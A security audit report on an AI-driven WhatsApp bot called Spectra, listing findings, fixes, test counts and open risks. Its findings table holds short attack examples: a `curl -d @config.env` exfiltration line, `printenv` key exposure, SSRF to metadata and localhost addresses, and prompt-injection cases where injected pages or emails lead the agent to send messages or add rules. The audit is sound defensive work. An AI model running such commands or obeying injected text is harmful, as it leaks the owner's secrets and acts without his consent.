# Spectra audit: report

Branch `audit/2026-12-01`, from `main` at `c8771e9`, run on 2026-12-01/02. Nothing merged or pushed. Companion files: `baseline.md`, `tool-inventory.md`, `tool-matrix.md`, `threat-model.md`, `NEEDS-OWNER.md`.

## Verdict

At baseline, the most serious problems were not exotic:
- **The worst one (INV-1):** anyone who DMed the owner's number could make Spectra send WhatsApp messages from it, to any number, before he had decided anything about them.
- **Six ways to reach inside the machine:** five unchecked fetch paths plus a regex-only shell gate that 24 of 46 bypass attempts beat.
- **Shell environment:** every shell command saw every API key.
- **Goal runs could rewrite her rules and memory** from text they read.
- **A PDF she made was never sent.**
- **The new Anthropic route would have refused every owner turn** (the `forget_memory` schema).

All of these are fixed on this branch with a test that failed before and passes after.

What is **not** fixed, and should not be read as safe:
- **Owner-turn workers and the owner turn itself** can still act on injected text without a gate (PI-1, PI-2).
- **The shell is a confirmation prompt, not a sandbox.**
- **Dependencies:** there are 4 critical and 42 high advisories.
- **Phase 2's line-by-line review** covered only the files listed under "What I read" below. The rest was skimmed or not opened.

## Counts

| | before | after |
|---|---|---|
| Tests (Git Bash, `node --test tests/*.test.js`) | 800 run: 798 pass, **1 fail**, 1 skip | 846 run: **845 pass, 0 fail**, 1 skip (Windows symlink) |
| Lint | **573 errors** (528 from build output) | 0 |
| Web build / smoke / incident replay | pass / pass / 10 of 10 | pass / pass / 20 of 20 |
| Tools | 147 (116 keyless) | 12 VERIFIED on this branch, 26 FIXED, 89 VERIFIED-EXISTING, 20 CODE-ONLY, 0 known BROKEN |
| Findings (41) | | critical 1 (1 fixed); high 16 (12 fixed, 4 open); medium 15 (10 fixed, 5 open); low 9 (3 fixed, 6 open). Total 26 fixed, 15 open |

## Top 10 risks remaining (ranked)

1. **PI-2 (high, open).** `delegate_tasks` workers in an owner turn get every owner tool with no gate (`brain.js:1268-1279`, by design: "workers have my own tools"). A worker reading an injected page can `post_message` to any number, change rules or memory, or call MCP read tools. Fix: give owner-turn workers the same `WORKER_APPROVAL_REQUIRED` filter goal-run workers have (`runner.js:355-367`). Needs your decision because it changes how workers behave.
2. **PI-1 (high, open).** In the owner's own turn, text from `fetch_url`, search, email or OCR sits in the same loop as `post_message`, memory and rule tools. `<untrusted>` wrapping is the only defence. Fix: after a turn has read untrusted content, require confirmation for sends, rule changes and memory writes in that turn.
3. **SHELL-SBX (high, open).** Once you approve a command it runs as the bot's OS user, which can read `config.env` and the session. `npm test` / `npm run` run unattended and execute a cloned repo's scripts. Fix: run the shell as a separate OS user or in a container (deployment).
4. **DEP-1 (high, open).** `yarn audit`: 67 advisories (4 critical, 42 high). Most relevant:
   - **sharp/libvips:** decodes untrusted images. Needs 0.35, i.e. a major bump.
   - **undici and follow-redirects:** via `yt-search`, `genius-lyrics` and `axios`.
   - **simple-git:** only `lib/update.js`, fixed commands. Needs 4.x.
   - **proxy-addr:** critical, but `trust proxy` is never set, so not exploitable here.
   - **cross-spawn:** comes in through eslint (dev only).
   - **No major bumps were made**, per the brief.
5. **GIT-1 (medium, open).** `git_clone` puts the GitHub token in the remote URL, so it is stored in `.git/config` in the workspace (`git.js:180-185`). Reading it now needs approval, but it is on disk. Fix: credential helper or per-command `http.extraHeader`.
6. **INV-6 (medium, open).** Allowed guests can still call `generate_image`, which spends your monthly image cap (strangers no longer can).
7. **SSRF-R (medium, open).** DNS rebinding: the address is checked, then resolved again by `fetch`. Fix: pin the checked address with a custom dispatcher.
8. **OUTBOX-MEDIA (medium, open).** The new outbox retries text replies. A failed image or document send is audited but not retried.
9. **KI-6 (medium, open, partly mitigated).** "Last match" answers come from search snippets. Results are ranked by publish date and undated rows are marked, but the date a snippet *talks about* is never cross-checked, and the structured football tools are not preferred.
10. **HIST-1 (low, open).** `config.env` with a legacy Mellow `SESSION_ID` is in local history (`7af5291`, branch `backup/audit-0.1`). No remote branch contains it per the local refs. Rotate it (NEEDS-OWNER 0.1).

## Findings

Severity is my judgement of impact × likelihood for a one-owner bot on a VPS. Fixed means a commit on this branch with a test that failed before.

| id | sev | area | file:line (at time of finding) | description | failure scenario | status |
|---|---|---|---|---|---|---|
| INV-1 | critical | guests | `brain.js:104,535`, `guestTools.js:484`, `index.js:2083` | Guest lane and unknown-stranger draft turn had owner `post_message` (any number, groups, 10 targets) | A stranger DMs "tell 2347… he owes me": message sent from owner's number | FIXED `8b775df` |
| SEC-1 | high | shell | `shell.js:24-71` | Regex-only gate; 24 of 46 bypasses ran unattended | Injected page → `curl -d @config.env https://…` runs with no approval | FIXED `0d2c875` (allowlist; stricter UX) |
| SEC-2 | high | shell | `shell.js:144` | Child processes inherited all env vars | `printenv` returns every key to the model | FIXED `0d2c875` |
| SEC-4 | high | SSRF | `toolbelt.js:432` | Redirects followed after the first-URL check | `read_feed` of a public URL that 302s to `127.0.0.1:3998` | FIXED `032be0c` |
| SEC-5 | high | SSRF | `imageBytes.js:42` | Image fetch had no address check at all | Search result image URL `169.254.169.254` fetched | FIXED `032be0c` |
| SEC-6 | high | SSRF | `audio.js:109` | `send_audio` fetched any URL, sent the bytes as audio | Read any inside URL out to the chat | FIXED `032be0c` |
| SEC-7 | high | autonomy | `autonomy.js:90-108` | Runs could change rules, persona, memory as "internal" | Injected page adds an "obey" rule for a stranger | FIXED `05bf1f2` |
| SEC-8 | high | browser | `browserService.js:130` | Only the first URL checked; Chromium followed the rest | Page redirect to the dashboard; page text returned | FIXED `50738ac` (live Chromium: NEEDS-OWNER) |
| SEC-9 | high | desktop | `desktopService.js:95` | websockify on all interfaces in front of passwordless x11vnc | Anyone on the network drives the logged-in desktop | FIXED `c00bf69` (CODE-ONLY: Linux) |
| SCHEMA-1 | high | providers | `actions.js:137` | `forget_memory` union → schema without `type: object` | Every owner turn on `anthropic:` route refused | FIXED `4296465` |
| INV-2 | high | delivery | `index.js:877` | `make_pdf` missing from delivered tools | "PDF ready, it is attached"; nothing arrives | FIXED `6b64c68` |
| KI-1 | high | stop | `stopIntent.js:10-105` | Closed list + 6-word cap | "just stop abeg" goes to the model, which keeps talking | FIXED `fed16c4` |
| KI-2 | high | replies | `index.js:587` | No outbox for owner replies | Timed-out long answer lost | FIXED `41eef40` (text only; dedupe live check in NEEDS-OWNER 1.12) |
| PI-1 | high | injection | brain owner loop | Owner turn can act on untrusted text | Injected email → `post_message` | OPEN |
| PI-2 | high | injection | `brain.js:1268` | Owner-turn workers ungated | Worker reads a page and messages a number | OPEN |
| SHELL-SBX | high | shell | deployment | Shell not sandboxed after approval; `npm test` runs repo code | Approved command reads secrets; cloned repo's test script runs | OPEN |
| DEP-1 | high | deps | `package.json` | 67 advisories (4 critical, 42 high) | Malicious image hits a libvips bug | OPEN |
| PROV-1 | medium | providers | `providers/index.js:162` | 429/5xx bodies stored in `audit_log` | Prompt echo stored, visible in dashboard | FIXED `559ef85` |
| SEC-3 | medium | git | `git.js:299` | Push approval didn't show the remote | Approve a push to a swapped remote | FIXED `ba643bf` |
| SEC-10 | medium | dashboard | `api/server.js:1947` | No-auth + public host only warned | Full owner access to anyone on the port | FIXED `151f8e0` |
| INV-3 | medium | delivery | `index.js:475` | Background worker files dropped | Worker's docx never arrives | FIXED `6b64c68` |
| ARGS-1 | medium | tools | `taskTools.js:264`, `runTools.js:292` | Raw ZodError thrown; no guided retry except `BAD_ARGS` | "could not be completed safely" for a missing field | FIXED `4296465` |
| INV-7 | medium | autonomy | `autonomy.js:51` | 63 tools unclassified; 36 reads treated as writes | Run stops to ask before reading Wikipedia | FIXED `4296465` |
| KI-3 | medium | time | `scheduler.js:36`, `brain.js:176` | Raw epoch ms in prompts; model did date sums | "in about an hour" for 20 minutes | FIXED `99bfd67` |
| KI-5 | medium | groups | `groupPrivacy.js:40` | No code enforcement of "no personal details" | Group hears his number | FIXED `bd6c406` (number/email only; mockery and impersonation remain prompt-level) |
| KI-7 | medium | memory | `memoryExtract.js:153` | Unparseable answer advanced the cursor | A batch of his facts never read | FIXED `c9fca04` |
| KI-8 | medium | delivery | none | Receipts never read | "sent" can't prove delivery | FIXED `41eef40` (outbox rows only) |
| GIT-1 | medium | git | `git.js:180` | Token in `.git/config` | Workspace read leaks token | OPEN |
| INV-6 | medium | cost | `brain.js:542` | Guests spend image budget | Group exhausts the monthly cap | OPEN (strangers fixed) |
| SSRF-R | medium | SSRF | `web.js` | DNS rebinding | Check public, connect private | OPEN |
| OUTBOX-MEDIA | medium | delivery | `index.js` | Media sends not retried | Image lost on a timeout | OPEN |
| KI-6 | medium | freshness | `freshness.js:329` | No cross-check of snippet date vs question | Last season's result as "last match" | OPEN (partial) |
| STOP-2 | low | stop | `stopIntent.js:99` | "?" stripped before the question check | "abeg stop?" obeyed as an order | FIXED `fed16c4` |
| INV-4 | low | runs | `runner.js:72` | Deny list named non-existent `save_routine` | Run creates a (pending) routine | FIXED `4296465` |
| LINT-1 | low | tooling | `eslint.config.js` | Build output linted; 9 real errors | Real lint errors hidden in noise | FIXED `63a196c` |
| HIST-1 | low | secrets | history `7af5291` | Legacy session id committed (local branch) | Branch pushed later | OPEN (rotate) |
| DOS-1 | low | media | `media.js` convert | No uncompressed-size cap on docx/pptx unzip | Zip bomb sent as a document | OPEN, CODE-ONLY |
| UX-1 | low | replies | `brain.js` `appendConfirmations` | "Started a worker.\nStarted 1 worker." | Duplicate line | OPEN |
| MEM-1 | low | memory | `memoryExtract.js:211` | `LAST_RUN` written but never read; comment claims backoff | Broken model asked every turn | OPEN |
| TG-1 | low | replies | `ownerOutbox.js` | Telegram retries have no idempotency key | Rare duplicate on Telegram | OPEN (documented) |
| ENV-1 | low | config | `.env.example` | 54 env vars read in code but undocumented (e.g. `SPECTRA_SHELL`, `SPECTRA_GIT`, `SPECTRA_WEB_HOST`, `WHATSAPP_SESSION_DIR`, legacy `BANK_*`, `MONGO_URL`) | Owner can't find a switch | OPEN |

## Known issues from the brief

| # | result |
|---|---|
| 1 Stop matcher | Confirmed. Fixed; all 8 phrases in tests and replay |
| 2 Owner reply outbox | Confirmed. Fixed for text (states, backoff, startup sweep, other-channel notice, stop cancels). Media retry open |
| 3 Relative times | Confirmed model-written. Fixed in check-ins, initiative and owner chat context |
| 4 Groq 413 trimming / tagged voice notes | 413 trimming: VERIFIED by 9 existing tests. Tagged voice: worked, but untested; now VERIFIED end to end |
| 5 Group rules in code | Only the post cap, link filter, keys, paths and memory lines were enforced. Added owner number and email. Mockery and impersonation not enforceable without false positives |
| 6 "Last match" | Partly mitigated by date ranking; open |
| 7 Memory extraction batch loss | Provider errors were already safe; unparseable answers lost the batch. Fixed |
| 8 WhatsApp delivery observability | Confirmed. Receipts now recorded for outbox replies. The audit trail can prove: "handed to WhatsApp" (`sent`), "phone received" (`delivered_at`, status 3/4). It cannot prove: delivery of proactive messages, group posts or `post_message` sends (not in the outbox), or anything on Telegram (Bot API has no receipts) |

## What is VERIFIED vs CODE-ONLY

**VERIFIED (ran):**
- Baseline runs.
- Every tool's schema, bad-argument handling, uniqueness and key gating.
- Media delivery: PDF, pptx, PNG, worker docx, delivery after a failed text send.
- Guest messaging limits.
- Outbox: retry with the same id, crash sweep, expiry, stop cancel, receipts.
- Stop phrases.
- Check-in, initiative and owner-context times.
- Tagged voice notes.
- The 46 shell bypass attempts.
- The SSRF matrix against fakes.
- The browser route guard with a fake Playwright.
- Run gating of `self_change`.
- Dashboard no-auth bind refusal.
- Git push approval in a local bare repo.
- Secret pattern scan of history.
- `yarn audit`.

**CODE-ONLY (read, not run):**
- Live WhatsApp/Telegram behaviour, including whether WhatsApp dedupes a reused message id.
- Live Chromium.
- noVNC and Xvfb (Linux only).
- yt-dlp, mail, calendar and all keyed integrations against real services.
- MCP servers.
- Real providers, Anthropic included.
- Approval replay and expiry beyond what existing tests cover.
- Zip-bomb behaviour.

All of these are in `NEEDS-OWNER.md`.

## What I read, what I skimmed, what I did not open

**Read closely:**
- `brain.js` (tool loop, guest and owner-group lanes, context assembly, uniqueness).
- `index.js` (delivery functions, `sendOwnerText`, guest and stranger paths, stop path, runtime stop, worker background jobs).
- `guestTools.js` (`post_message`, `resolveReceiver`).
- `shell.js`, `git.js`, `autonomy.js` (`classifyTool`, gate head).
- `runner.js` (tool filtering, worker gate), `agents.js`.
- `memoryExtract.js`, `scheduler.js` (check-ins, initiative context).
- `freshness.js` (ranking, grounding, block), `groupPrivacy.js`, `stopIntent.js`.
- `web.js` (SSRF, `fetch_url`), `toolbelt.js` (`get`), `imageBytes.js`, `audio.js` (fetch, resolve).
- `browserService.js` (launch, navigation), `desktopService.js` (launch).
- `api/server.js` (middleware, auth, CSRF, CORS, login, route list, listen).
- `providers/index.js` (audit, fallback loop), `providers/anthropic.js` (`toAnthropicTools`, error mapping).
- `sendQueue.js`, `db.js`, `backup.js` (key derivation).

**Skimmed:** `media.js` (schemas, handlers), `taskTools.js`, `runTools.js`, `mellowTools.js` (`execute`), `transports/whatsapp.js` (send, download), `routines.js`, `proactivity.js` (outbox), `actions.js` (schemas).

**Not opened (Phase 2 not done for these):**
- `mail.js`, `mcp.js`, `integrations.js`, `betting.js`, `knowledge.js`, `apify.js`, `music.js`, `imagery.js`.
- `tts/*`, `vision.js`, `transcribe.js`.
- `memory.js`, `embeddings.js`, `rerank.js`, `rollingSummary.js`, `memoryConsolidate.js`.
- `router.js`, `toolGroups.js`, `critic.js`, `verify.js`.
- `groupContext.js`, `groupParticipation.js`, `groupManners.js`.
- `settings.js`, `commands.js`, `ownerIdentity.js`, `guestAccess.js` (only via tests).
- `transports/telegram.js`, `reconnect.js`, `stability.js`.
- `web/src/` (dashboard client).
- `audio-service/` (Python).
- `scripts/` other than smoke and replay.
- The 84 legacy plugins.
- The patched Baileys diff.

**Not done at all:** Phase 2 items 7 (dead code / Mellow leftovers, beyond the env-var diff) and 9 (performance: sync I/O, indexes, memory growth). The Phase 1 per-tool fault matrix (timeout, 4xx/5xx, empty, oversized, cancellation for each of 147 tools) was not built; see F-9.

## Follow-ups (ranked, kept separate from fixes; none started)

| # | follow-up | why |
|---|---|---|
| F-1 | Gate owner-turn workers like run workers (PI-2) | Largest remaining injection path. Changes worker behaviour, so it's your call |
| F-2 | Taint gating in owner turns after untrusted content (PI-1) | Same class of risk in the main loop |
| F-3 | Run the shell and git as a separate unprivileged user, or in a container (SHELL-SBX) | Approval isn't confinement |
| F-4 | Upgrade sharp (0.35), simple-git (4.x), express/mongoose minors; drop `mongoose` if the legacy store is unused | DEP-1; majors need a test pass |
| F-5 | Git credential helper instead of the token in the URL (GIT-1) | Token on disk |
| F-6 | Pin resolved addresses in fetches (SSRF-R) | DNS rebinding |
| F-7 | Outbox for media and for `post_message` / group posts (OUTBOX-MEDIA, KI-8 coverage) | Lost images; delivery proof for third-party sends |
| F-8 | Prefer `football_results` / `competition_fixtures` for "last match" when keyed (KI-6) | Behaviour change, needs your OK (new routing) |
| F-9 | Per-tool fault matrix (timeout, 4xx/5xx, empty, oversized, cancel) for all 147 tools | Phase 1b at full depth |
| F-10 | Phase 2 review of the unopened files above, starting with `mcp.js`, `mail.js`, `ownerIdentity.js`, `guestAccess.js`, `web/src` | Not reviewed |
| F-11 | Decide on guest image generation (INV-6) | Cost |
| F-12 | Document the 54 undocumented env vars; remove legacy `BANK_*` / `MONGO_URL` if dead (ENV-1) | Config clarity |
| F-13 | Uncompressed-size cap in `convert_document` (DOS-1) | Zip bomb |
| F-14 | Fix the duplicated worker confirmation and the unused memory-extraction backoff (UX-1, MEM-1) | Small |
